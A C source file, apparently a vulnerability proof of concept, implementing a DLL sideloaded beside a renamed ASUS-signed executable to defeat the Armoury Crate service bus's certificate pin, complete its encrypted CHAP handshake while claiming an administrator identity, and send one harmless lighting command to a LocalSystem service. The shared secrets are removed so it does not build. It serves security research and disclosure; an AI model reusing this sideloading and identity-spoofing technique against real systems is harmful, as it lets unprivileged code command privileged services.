/* BENIGN bus client for the ASUS Armoury Crate StreamPlugin loopback bus.
 * Proof of concept.
 *
 * Deployed as CommonPlugin.dll beside a renamed copy of a genuine ASUS-signed EXE so that the
 * *process image* satisfies the bus peer-verify Authenticode certificate pin. All work happens
 * inside DllMain because the host EXE exits within milliseconds of process start.
 *
 * It does exactly this and nothing else:
 *   - reads the LocalSystem service's listening port from the Everyone-readable shared section
 *   - opens ONE TCP connection to 127.0.0.1:<port>
 *   - completes version / ECDH-P521 / CHAP / AES-256-GCM handshake
 *   - sends ONE request:  Cmd = "SetFestivalsEffect", Festival_Effect = <egg>, Festival_Switch = 1
 *   - reads cfg.txt from, and logs to bus.log in, the directory of its host EXE
 * NO persistence, NO registry writes, NO token manipulation, NO process creation,
 * NO file writes anywhere except its own log.
 */
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <mswsock.h>
#include <sddl.h>
#include <bcrypt.h>

#ifndef BCRYPT_SUCCESS
#define BCRYPT_SUCCESS(s) (((NTSTATUS)(s)) >= 0)
#endif
#ifndef KDF_HASH_ALGORITHM
#define KDF_HASH_ALGORITHM 0x0
#endif
#ifndef KDF_USE_SECRET_AS_HMAC_KEY_FLAG
#define KDF_USE_SECRET_AS_HMAC_KEY_FLAG 1
#endif
#ifndef BCRYPTBUFFER_VERSION
#define BCRYPTBUFFER_VERSION 0
#endif

/* cfg.txt (line1: egg name, line2: my area, line3: security) and bus.log live next to the host EXE */
static char LOGPATH[MAX_PATH] = "bus.log";
static char CFGPATH[MAX_PATH] = "cfg.txt";
static void init_paths(void)
{
    char d[MAX_PATH]; DWORD n = GetModuleFileNameA(NULL, d, MAX_PATH);
    if (!n || n >= MAX_PATH) return;
    char *p = d + lstrlenA(d); while (p > d && *p != '\\') p--; *p = 0;
    wsprintfA(LOGPATH, "%s\\bus.log", d); wsprintfA(CFGPATH, "%s\\cfg.txt", d);
}

static SOCKET            g_s   = INVALID_SOCKET;
static BCRYPT_KEY_HANDLE g_aes = NULL;
static BCRYPT_ALG_HANDLE g_hAes = NULL, g_hRng = NULL, g_hSha512 = NULL;
static unsigned          g_sn  = 0;

/* ------------------------------------------------------------------ logging */
static void L(const char *fmt, ...)
{
    char line[3072]; va_list ap; va_start(ap, fmt);
    wvsprintfA(line, fmt, ap); va_end(ap);
    SYSTEMTIME st; GetLocalTime(&st);
    char buf[3300];
    wsprintfA(buf, "%02d:%02d:%02d.%03d %s\r\n", st.wHour, st.wMinute, st.wSecond, st.wMilliseconds, line);
    HANDLE h = CreateFileA(LOGPATH, FILE_APPEND_DATA, FILE_SHARE_READ|FILE_SHARE_WRITE,
                           NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h != INVALID_HANDLE_VALUE) { DWORD w; WriteFile(h, buf, lstrlenA(buf), &w, NULL); CloseHandle(h); }
}

static void hexdump(const char *tag, const unsigned char *b, int n)
{
    int i, j;
    L("%s (%d bytes)", tag, n);
    for (i = 0; i < n && i < 512; i += 16) {
        char hx[80] = {0}, as[24] = {0}, line[160];
        int k = 0, m = 0;
        for (j = 0; j < 16 && i + j < n; j++) {
            wsprintfA(hx + k, "%02x ", b[i+j]); k += 3;
            as[m++] = (b[i+j] >= 32 && b[i+j] < 127) ? (char)b[i+j] : '.';
        }
        as[m] = 0;
        wsprintfA(line, "  %04x  %-48s |%s|", i, hx, as);
        L("%s", line);
    }
}

/* ------------------------------------------------------------------ helpers */
static int recv_exact(unsigned char *b, int n)
{
    int got = 0;
    while (got < n) {
        int r = recv(g_s, (char *)b + got, n - got, 0);
        if (r <= 0) { L("  recv_exact: r=%d wsa=%d after %d/%d", r, WSAGetLastError(), got, n); return 0; }
        got += r;
    }
    return 1;
}
static int send_all(const unsigned char *b, int n)
{
    int sent = 0;
    while (sent < n) {
        int r = send(g_s, (const char *)b + sent, n - sent, 0);
        if (r <= 0) { L("  send_all: r=%d wsa=%d", r, WSAGetLastError()); return 0; }
        sent += r;
    }
    return 1;
}

/* --------------------------------------------------------- GCM frame layer */
/* wire frame := u32 LE (12+ptlen+16) || nonce[12] || ct[ptlen] || tag[16] */
static int send_frame(const unsigned char *pt, int ptlen)
{
    unsigned char nonce[12], tag[16];
    unsigned char out[8192];
    if (ptlen + 32 > (int)sizeof(out)) { L("send_frame: too big %d", ptlen); return 0; }
    if (!BCRYPT_SUCCESS(BCryptGenRandom(g_hRng, nonce, 12, 0))) { L("GenRandom nonce failed"); return 0; }

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
    BCRYPT_INIT_AUTH_MODE_INFO(ai);
    ai.pbNonce = nonce; ai.cbNonce = 12;
    ai.pbTag   = tag;   ai.cbTag   = 16;
    ai.pbAuthData = NULL; ai.cbAuthData = 0;

    ULONG cb = 0;
    NTSTATUS st = BCryptEncrypt(g_aes, (PUCHAR)pt, ptlen, &ai, NULL, 0,
                                out + 4 + 12, ptlen, &cb, 0);
    if (!BCRYPT_SUCCESS(st)) { L("BCryptEncrypt 0x%08x", (unsigned)st); return 0; }
    unsigned int flen = 12 + ptlen + 16;
    out[0] = (unsigned char)(flen & 0xff);
    out[1] = (unsigned char)((flen >> 8) & 0xff);
    out[2] = (unsigned char)((flen >> 16) & 0xff);
    out[3] = (unsigned char)((flen >> 24) & 0xff);
    memcpy(out + 4, nonce, 12);
    memcpy(out + 4 + 12 + ptlen, tag, 16);
    return send_all(out, 4 + flen);
}

static int recv_frame(unsigned char *pt, int maxpt, int *outlen)
{
    unsigned char hdr[4];
    if (!recv_exact(hdr, 4)) return 0;
    unsigned int flen = hdr[0] | (hdr[1]<<8) | (hdr[2]<<16) | ((unsigned)hdr[3]<<24);
    if (flen < 28 || flen > 8192) { L("recv_frame: bad frame len %u", flen); return 0; }
    unsigned char body[8192];
    if (!recv_exact(body, (int)flen)) return 0;
    int ctlen = (int)flen - 28;
    if (ctlen > maxpt) { L("recv_frame: pt %d > max %d", ctlen, maxpt); return 0; }

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
    BCRYPT_INIT_AUTH_MODE_INFO(ai);
    ai.pbNonce = body; ai.cbNonce = 12;
    ai.pbTag   = body + 12 + ctlen; ai.cbTag = 16;
    ai.pbAuthData = NULL; ai.cbAuthData = 0;

    ULONG cb = 0;
    NTSTATUS st = BCryptDecrypt(g_aes, body + 12, ctlen, &ai, NULL, 0, pt, ctlen, &cb, 0);
    if (!BCRYPT_SUCCESS(st)) { L("BCryptDecrypt 0x%08x", (unsigned)st); return 0; }
    *outlen = (int)cb;
    return 1;
}

/* --------------------------------------------------------------- CHAP table */
/* one shared secret for each pair of areas */
typedef struct { unsigned char c, r; unsigned char s[16]; } chap_t;
/* The 14 shared secrets belong to ASUS and were removed from the public copy,
 * so this file does not build into a working client. */
#error "CHAP table removed from the public copy"
static const chap_t CHAP[] = { {0,0,{0}} };
static const unsigned char *chap_secret(unsigned char c, unsigned char r)
{
    int i; for (i = 0; i < (int)(sizeof(CHAP)/sizeof(CHAP[0])); i++)
        if (CHAP[i].c == c && CHAP[i].r == r) return CHAP[i].s;
    return NULL;
}
/* digest = SHA512( sn(1) || secret(16) || guid(16) ) */
static int chap_digest(unsigned char sn, const unsigned char *secret, const unsigned char *guid, unsigned char *out64)
{
    unsigned char in[33];
    in[0] = sn; memcpy(in + 1, secret, 16); memcpy(in + 17, guid, 16);
    BCRYPT_HASH_HANDLE h = NULL;
    if (!BCRYPT_SUCCESS(BCryptCreateHash(g_hSha512, &h, NULL, 0, NULL, 0, 0))) return 0;
    BCryptHashData(h, in, 33, 0);
    NTSTATUS st = BCryptFinishHash(h, out64, 64, 0);
    BCryptDestroyHash(h);
    return BCRYPT_SUCCESS(st);
}

/* ------------------------------------------------------------- TLV encoding */
typedef struct { unsigned char b[4096]; int n; } vs_t;
static void vs_init(vs_t *v) { v->n = 0; }
static void vs_put(vs_t *v, const char *key, unsigned char tag, const void *val, int vlen)
{
    int kl = lstrlenA(key);
    v->b[v->n++] = (unsigned char)kl;
    memcpy(v->b + v->n, key, kl); v->n += kl;
    v->b[v->n++] = tag;
    v->b[v->n++] = (unsigned char)(vlen & 0xff);
    v->b[v->n++] = (unsigned char)((vlen >> 8) & 0xff);
    v->b[v->n++] = (unsigned char)((vlen >> 16) & 0xff);
    v->b[v->n++] = (unsigned char)((vlen >> 24) & 0xff);
    if (vlen) memcpy(v->b + v->n, val, vlen);
    v->n += vlen;
}
static void vs_int(vs_t *v, const char *key, unsigned char tag, unsigned int val)
{
    unsigned char t[4]; t[0]=val&0xff; t[1]=(val>>8)&0xff; t[2]=(val>>16)&0xff; t[3]=(val>>24)&0xff;
    vs_put(v, key, tag, t, 4);
}
static void vs_wstr(vs_t *v, const char *key, const wchar_t *s)
{
    int cch = lstrlenW(s);
    vs_put(v, key, 0x10, s, cch * 2);          /* UTF-16LE, no NUL on the wire */
}
static void vs_bool(vs_t *v, const char *key, int b)
{
    unsigned char t = b ? 1 : 0; vs_put(v, key, 0x01, &t, 1);
}

/* send one ValueSet = 2 frames (u32 size, then the bytes) */
static int send_vs(vs_t *v)
{
    unsigned char sz[4];
    sz[0]=v->n&0xff; sz[1]=(v->n>>8)&0xff; sz[2]=(v->n>>16)&0xff; sz[3]=(v->n>>24)&0xff;
    if (!send_frame(sz, 4)) return 0;
    return send_frame(v->b, v->n);
}

/* ------------------------------------------------------------------- config */
static wchar_t g_egg[128]   = L"EggUIN1";
static unsigned char g_area = 0x01;      /* Console */
static unsigned int  g_sec  = 0xFE;      /* Admin */

static void load_cfg(void)
{
    HANDLE f = CreateFileA(CFGPATH, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return;
    char b[512] = {0}; DWORD got = 0;
    ReadFile(f, b, sizeof(b) - 1, &got, NULL); CloseHandle(f);
    /* line 1 = egg name, line 2 = area (decimal), line 3 = security (decimal) */
    char *p = b, *lines[3] = {0,0,0}; int li = 0;
    lines[li++] = p;
    while (*p && li < 3) { if (*p == '\n') { *p = 0; lines[li++] = p + 1; } else if (*p == '\r') *p = 0; p++; }
    while (*p) { if (*p == '\r' || *p == '\n') *p = 0; p++; }
    if (lines[0] && lines[0][0]) {
        int i = 0; while (lines[0][i] && i < 127) { g_egg[i] = (wchar_t)(unsigned char)lines[0][i]; i++; }
        g_egg[i] = 0;
    }
    if (lines[1] && lines[1][0]) {
        int v = 0, i = 0; while (lines[1][i] >= '0' && lines[1][i] <= '9') { v = v*10 + (lines[1][i]-'0'); i++; }
        if (v) g_area = (unsigned char)v;
    }
    if (lines[2] && lines[2][0]) {
        int v = 0, i = 0; while (lines[2][i] >= '0' && lines[2][i] <= '9') { v = v*10 + (lines[2][i]-'0'); i++; }
        if (v) g_sec = (unsigned int)v;
    }
}

/* ---------------------------------------------------------------- identity */
static void mysid(char *out, int cb)
{
    HANDLE tok = NULL; lstrcpynA(out, "UNKNOWN", cb);
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        DWORD len = 0; GetTokenInformation(tok, TokenUser, NULL, 0, &len);
        if (len) {
            TOKEN_USER *tu = (TOKEN_USER*)LocalAlloc(LPTR, len);
            if (tu && GetTokenInformation(tok, TokenUser, tu, len, &len)) {
                LPSTR s = NULL;
                if (ConvertSidToStringSidA(tu->User.Sid, &s)) { lstrcpynA(out, s, cb); LocalFree(s); }
            }
            if (tu) LocalFree(tu);
        }
        CloseHandle(tok);
    }
}

static int read_port(unsigned short *port)
{
    HANDLE h = OpenFileMappingW(FILE_MAP_READ, FALSE, L"Global\\AC.Service.StreamService_Port");
    if (!h) { L("OpenFileMapping failed gle=%lu", GetLastError()); return 0; }
    void *v = MapViewOfFile(h, FILE_MAP_READ, 0, 0, 0);
    if (!v) { L("MapViewOfFile failed gle=%lu", GetLastError()); CloseHandle(h); return 0; }
    *port = *(unsigned short *)v;
    UnmapViewOfFile(v); CloseHandle(h);
    return 1;
}

/* =========================================================== the whole chain */
static void run(void)
{
    char sid[256], host[MAX_PATH];
    NTSTATUS st;

    init_paths();
    mysid(sid, sizeof(sid));
    GetModuleFileNameA(NULL, host, MAX_PATH);
    L("================ bus client start ================");
    L("pid=%lu  sid=%s", GetCurrentProcessId(), sid);
    L("host image=%s", host);

    load_cfg();
    { char eb[256]; int i = 0; while (g_egg[i] && i < 200) { eb[i] = (char)g_egg[i]; i++; } eb[i] = 0;
      L("config: egg=%s  myArea=0x%02x  security=0x%02x", eb, g_area, g_sec); }

    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2,2), &wsa) != 0) { L("WSAStartup failed"); return; }

    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&g_hRng, BCRYPT_RNG_ALGORITHM, NULL, 0))) { L("RNG open failed"); return; }
    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&g_hSha512, BCRYPT_SHA512_ALGORITHM, NULL, 0))) { L("SHA512 open failed"); return; }

    unsigned short port = 0;
    if (!read_port(&port)) { L("no bus port; abort"); return; }
    L("service bus port (Everyone-readable section) = %u", port);

    g_s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    struct sockaddr_in sa; ZeroMemory(&sa, sizeof(sa));
    sa.sin_family = AF_INET; sa.sin_port = htons(port); sa.sin_addr.s_addr = htonl(0x7f000001);
    if (connect(g_s, (struct sockaddr *)&sa, sizeof(sa)) != 0) { L("connect failed %d", WSAGetLastError()); return; }
    { struct sockaddr_in me; int ml = sizeof(me); getsockname(g_s, (struct sockaddr *)&me, &ml);
      L("TCP CONNECTED to 127.0.0.1:%u from local port %u", port, ntohs(me.sin_port)); }
    { DWORD tv = 15000; setsockopt(g_s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&tv, sizeof(tv)); }

    /* ---- stage 1: version, RAW. u16 major | u16 minor. Send 1.0 to skip KeepAliveSegment ---- */
    unsigned char ver[4] = { 0x01, 0x00, 0x00, 0x00 };
    if (!send_all(ver, 4)) return;
    unsigned char rver[4];
    if (!recv_exact(rver, 4)) { L("STAGE1 version: no reply (peer-verify probably REJECTED us)"); return; }
    hexdump("STAGE1 <-- server version", rver, 4);
    L("STAGE1 OK: server version %u.%u", rver[0]|(rver[1]<<8), rver[2]|(rver[3]<<8));

    /* ---- stage 2: ECDH P521, RAW, 04||X(66)||Y(66) ---- */
    BCRYPT_ALG_HANDLE hEcdh = NULL; BCRYPT_KEY_HANDLE hMe = NULL, hPeer = NULL;
    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&hEcdh, L"ECDH_P521", NULL, 0))) { L("ECDH open failed"); return; }
    if (!BCRYPT_SUCCESS(BCryptGenerateKeyPair(hEcdh, &hMe, 521, 0))) { L("GenerateKeyPair failed"); return; }
    if (!BCRYPT_SUCCESS(BCryptFinalizeKeyPair(hMe, 0))) { L("FinalizeKeyPair failed"); return; }
    unsigned char blob[256]; ULONG cbBlob = 0;
    st = BCryptExportKey(hMe, NULL, BCRYPT_ECCPUBLIC_BLOB, blob, sizeof(blob), &cbBlob, 0);
    if (!BCRYPT_SUCCESS(st) || cbBlob != 8 + 132) { L("ExportKey 0x%08x cb=%lu", (unsigned)st, cbBlob); return; }
    unsigned char mypub[133]; mypub[0] = 0x04; memcpy(mypub + 1, blob + 8, 132);
    if (!send_all(mypub, 133)) return;
    unsigned char peerpub[133];
    if (!recv_exact(peerpub, 133)) { L("STAGE2 ECDH: no peer key"); return; }
    L("STAGE2 OK: received peer public key (lead byte 0x%02x)", peerpub[0]);

    unsigned char pblob[8 + 132];
    *(unsigned int *)(pblob + 0) = 0x354B4345;   /* 'ECK5' = BCRYPT_ECDH_PUBLIC_P521_MAGIC */
    *(unsigned int *)(pblob + 4) = 66;
    memcpy(pblob + 8, peerpub + 1, 132);
    st = BCryptImportKeyPair(hEcdh, NULL, BCRYPT_ECCPUBLIC_BLOB, &hPeer, pblob, sizeof(pblob), 0);
    if (!BCRYPT_SUCCESS(st)) { L("ImportKeyPair 0x%08x", (unsigned)st); return; }

    BCRYPT_SECRET_HANDLE hSec = NULL;
    st = BCryptSecretAgreement(hMe, hPeer, &hSec, 0);
    if (!BCRYPT_SUCCESS(st)) { L("SecretAgreement 0x%08x", (unsigned)st); return; }

    wchar_t sha256[] = L"SHA256";
    BCryptBuffer kb; kb.cbBuffer = sizeof(sha256); kb.BufferType = KDF_HASH_ALGORITHM; kb.pvBuffer = sha256;
    BCryptBufferDesc kd; kd.ulVersion = BCRYPTBUFFER_VERSION; kd.cBuffers = 1; kd.pBuffers = &kb;
    unsigned char key32[32]; ULONG cbKey = 0;
    st = BCryptDeriveKey(hSec, L"HMAC", &kd, key32, 32, &cbKey, KDF_USE_SECRET_AS_HMAC_KEY_FLAG);
    if (!BCRYPT_SUCCESS(st) || cbKey != 32) { L("DeriveKey 0x%08x cb=%lu", (unsigned)st, cbKey); return; }
    L("STAGE2 OK: derived 32-byte session key");

    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&g_hAes, BCRYPT_AES_ALGORITHM, NULL, 0))) { L("AES open failed"); return; }
    if (!BCRYPT_SUCCESS(BCryptSetProperty(g_hAes, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                                          sizeof(BCRYPT_CHAIN_MODE_GCM), 0))) { L("set GCM failed"); return; }
    st = BCryptGenerateSymmetricKey(g_hAes, &g_aes, NULL, 0, key32, 32, 0);
    if (!BCRYPT_SUCCESS(st)) { L("GenerateSymmetricKey 0x%08x", (unsigned)st); return; }
    L("STAGE2 OK: AES-256-GCM transport established");

    /* ---- stage 3a: CHAP, we challenge first ---- */
    unsigned char rnd[17];
    BCryptGenRandom(g_hRng, rnd, 17, 0);
    unsigned char sn = rnd[0], guid[16];
    memcpy(guid, rnd + 1, 16);
    unsigned char c1[4] = { 0x01, sn, 22, 0x00 };
    if (!send_frame(c1, 4)) return;
    unsigned char c2[18]; c2[0] = 0x10; memcpy(c2 + 1, guid, 16); c2[17] = g_area;
    if (!send_frame(c2, 18)) return;

    unsigned char pt[4096]; int ptl = 0;
    if (!recv_frame(pt, sizeof(pt), &ptl)) { L("STAGE3 challenge: no response header"); return; }
    hexdump("STAGE3 <-- chap resp hdr", pt, ptl);
    if (ptl != 4 || pt[0] != 0x02 || pt[1] != sn) { L("STAGE3 unexpected chap response header"); return; }
    if (!recv_frame(pt, sizeof(pt), &ptl)) { L("STAGE3 challenge: no digest"); return; }
    if (ptl != 66 || pt[0] != 0x40) { L("STAGE3 unexpected digest frame (len %d tag 0x%02x)", ptl, pt[0]); return; }
    unsigned char peer_area = pt[65];
    L("STAGE3 peer declares area 0x%02x", peer_area);
    {
        const unsigned char *sec = chap_secret(g_area, peer_area);
        unsigned char want[64];
        int ok = 0;
        if (sec && chap_digest(sn, sec, guid, want)) ok = (memcmp(want, pt + 1, 64) == 0);
        L("STAGE3 peer digest verify (SECRET[0x%02x][0x%02x]) = %s", g_area, peer_area, ok ? "MATCH" : "MISMATCH");
    }
    unsigned char c3[4] = { 0x03, sn, 4, 0x00 };
    if (!send_frame(c3, 4)) return;

    /* ---- stage 3b: CHAP, now the server challenges us ---- */
    if (!recv_frame(pt, sizeof(pt), &ptl)) { L("STAGE3b: no challenge header"); return; }
    if (ptl != 4 || pt[0] != 0x01) { hexdump("STAGE3b unexpected", pt, ptl); return; }
    unsigned char sn2 = pt[1];
    if (!recv_frame(pt, sizeof(pt), &ptl)) { L("STAGE3b: no challenge body"); return; }
    if (ptl != 18 || pt[0] != 0x10) { hexdump("STAGE3b unexpected body", pt, ptl); return; }
    unsigned char guid2[16]; memcpy(guid2, pt + 1, 16);
    unsigned char chal_area = pt[17];
    L("STAGE3b server challenges as area 0x%02x (sn=0x%02x)", chal_area, sn2);
    {
        const unsigned char *sec = chap_secret(chal_area, g_area);
        unsigned char dig[64];
        if (!sec) { L("STAGE3b no SECRET[0x%02x][0x%02x]", chal_area, g_area); return; }
        if (!chap_digest(sn2, sec, guid2, dig)) { L("STAGE3b digest failed"); return; }
        unsigned char r1[4] = { 0x02, sn2, 70, 0x00 };
        if (!send_frame(r1, 4)) return;
        unsigned char r2[66]; r2[0] = 0x40; memcpy(r2 + 1, dig, 64); r2[65] = g_area;
        if (!send_frame(r2, 66)) return;
    }
    if (!recv_frame(pt, sizeof(pt), &ptl)) { L("STAGE3b: no verdict"); return; }
    hexdump("STAGE3b <-- verdict", pt, ptl);
    if (ptl == 4 && pt[0] == 0x03) L("STAGE3b HANDSHAKE ACCEPTED (verdict 0x03)");
    else { L("STAGE3b HANDSHAKE REJECTED (verdict 0x%02x)", pt[0]); return; }

    /* ---- stage 4: one request: Cmd=SetFestivalsEffect ---- */
    vs_t ident, recvr, payl;

    /* our endpoint identity; Area MUST equal the CHAP-claimed area. keys map-sorted. */
    unsigned char myguid[16] = { 0x11,0x22,0x33,0x44, 0x55,0x66, 0x77,0x88,
                                 0x99,0xaa, 0xbb,0xcc,0xdd,0xee,0xff,0x01 };
    vs_t vers; vs_init(&vers);
    vs_int(&vers, "Build",    0x02, 7);
    vs_int(&vers, "Major",    0x02, 6);
    vs_int(&vers, "Minor",    0x02, 5);
    vs_int(&vers, "Revision", 0x02, 0);

    vs_init(&ident);
    vs_int (&ident, "Area",     0x05, g_area);
    vs_int (&ident, "Feature",  0x05, 1);
    vs_wstr(&ident, "Name",     L"Core");
    vs_put (&ident, "Number",   0x04, myguid, 16);
    vs_int (&ident, "Security", 0x05, g_sec);
    vs_put (&ident, "Version",  0x20, vers.b, vers.n);

    /* AuraPlugin, from the service's own log: Number {6AD2878E-6F59-4F34-BEE4-3F5A994A006D} */
    unsigned char aura[16] = { 0x8e,0x87,0xd2,0x6a, 0x59,0x6f, 0x34,0x4f,
                               0xbe,0xe4, 0x3f,0x5a,0x99,0x4a,0x00,0x6d };
    vs_init(&recvr);
    vs_put(&recvr, "Number", 0x04, aura, 16);

    vs_init(&payl);
    vs_wstr(&payl, "Cmd",             L"SetFestivalsEffect");
    vs_wstr(&payl, "Festival_Effect", g_egg);
    vs_int (&payl, "Festival_Switch", 0x02, 1);
    vs_bool(&payl, "IsACSTrigger",    1);

    unsigned int total = 16 + (4 + ident.n) + (4 + recvr.n) + (4 + payl.n);
    unsigned char h[16];
    unsigned int kind = 1, type = 1, mysn = g_sn++;
    h[0]=kind&0xff;  h[1]=(kind>>8)&0xff;  h[2]=(kind>>16)&0xff;  h[3]=(kind>>24)&0xff;
    h[4]=mysn&0xff;  h[5]=(mysn>>8)&0xff;  h[6]=(mysn>>16)&0xff;  h[7]=(mysn>>24)&0xff;
    h[8]=total&0xff; h[9]=(total>>8)&0xff; h[10]=(total>>16)&0xff;h[11]=(total>>24)&0xff;
    h[12]=type&0xff; h[13]=(type>>8)&0xff; h[14]=(type>>16)&0xff; h[15]=(type>>24)&0xff;

    L("STAGE4 sending Request SN=%u total=%u (ident=%d recv=%d payload=%d)", mysn, total, ident.n, recvr.n, payl.n);
    hexdump("STAGE4 identity valueset", ident.b, ident.n);
    hexdump("STAGE4 receiver valueset", recvr.b, recvr.n);
    hexdump("STAGE4 payload valueset",  payl.b,  payl.n);

    if (!send_frame(h, 16)) return;
    if (!send_vs(&ident)) return;
    if (!send_vs(&recvr)) return;
    if (!send_vs(&payl))  return;
    L("STAGE4 request sent");

    /* ---- stage 5: read whatever comes back ---- */
    { DWORD tv = 20000; setsockopt(g_s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&tv, sizeof(tv)); }
    int i;
    for (i = 0; i < 12; i++) {
        if (!recv_frame(pt, sizeof(pt), &ptl)) break;
        hexdump("STAGE5 <-- frame", pt, ptl);
        if (ptl == 16) {
            unsigned int k  = pt[0]|(pt[1]<<8)|(pt[2]<<16)|((unsigned)pt[3]<<24);
            unsigned int s2 = pt[4]|(pt[5]<<8)|(pt[6]<<16)|((unsigned)pt[7]<<24);
            unsigned int tl = pt[8]|(pt[9]<<8)|(pt[10]<<16)|((unsigned)pt[11]<<24);
            unsigned int hr = pt[12]|(pt[13]<<8)|(pt[14]<<16)|((unsigned)pt[15]<<24);
            L("STAGE5 header: Kind=%u SN=%u TotalLen=%u HRESULT/Type=0x%08x", k, s2, tl, hr);
            if (k == 1 && s2 == mysn) L("STAGE5 *** THIS IS THE REPLY TO OUR REQUEST, HRESULT=0x%08x ***", hr);
        }
    }
    L("closing");
    closesocket(g_s);
    L("================ bus client done =================");
}

__declspec(dllexport) void stub(void) { }

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r)
{
    (void)h; (void)r;
    if (reason == DLL_PROCESS_ATTACH) run();
    return TRUE;
}
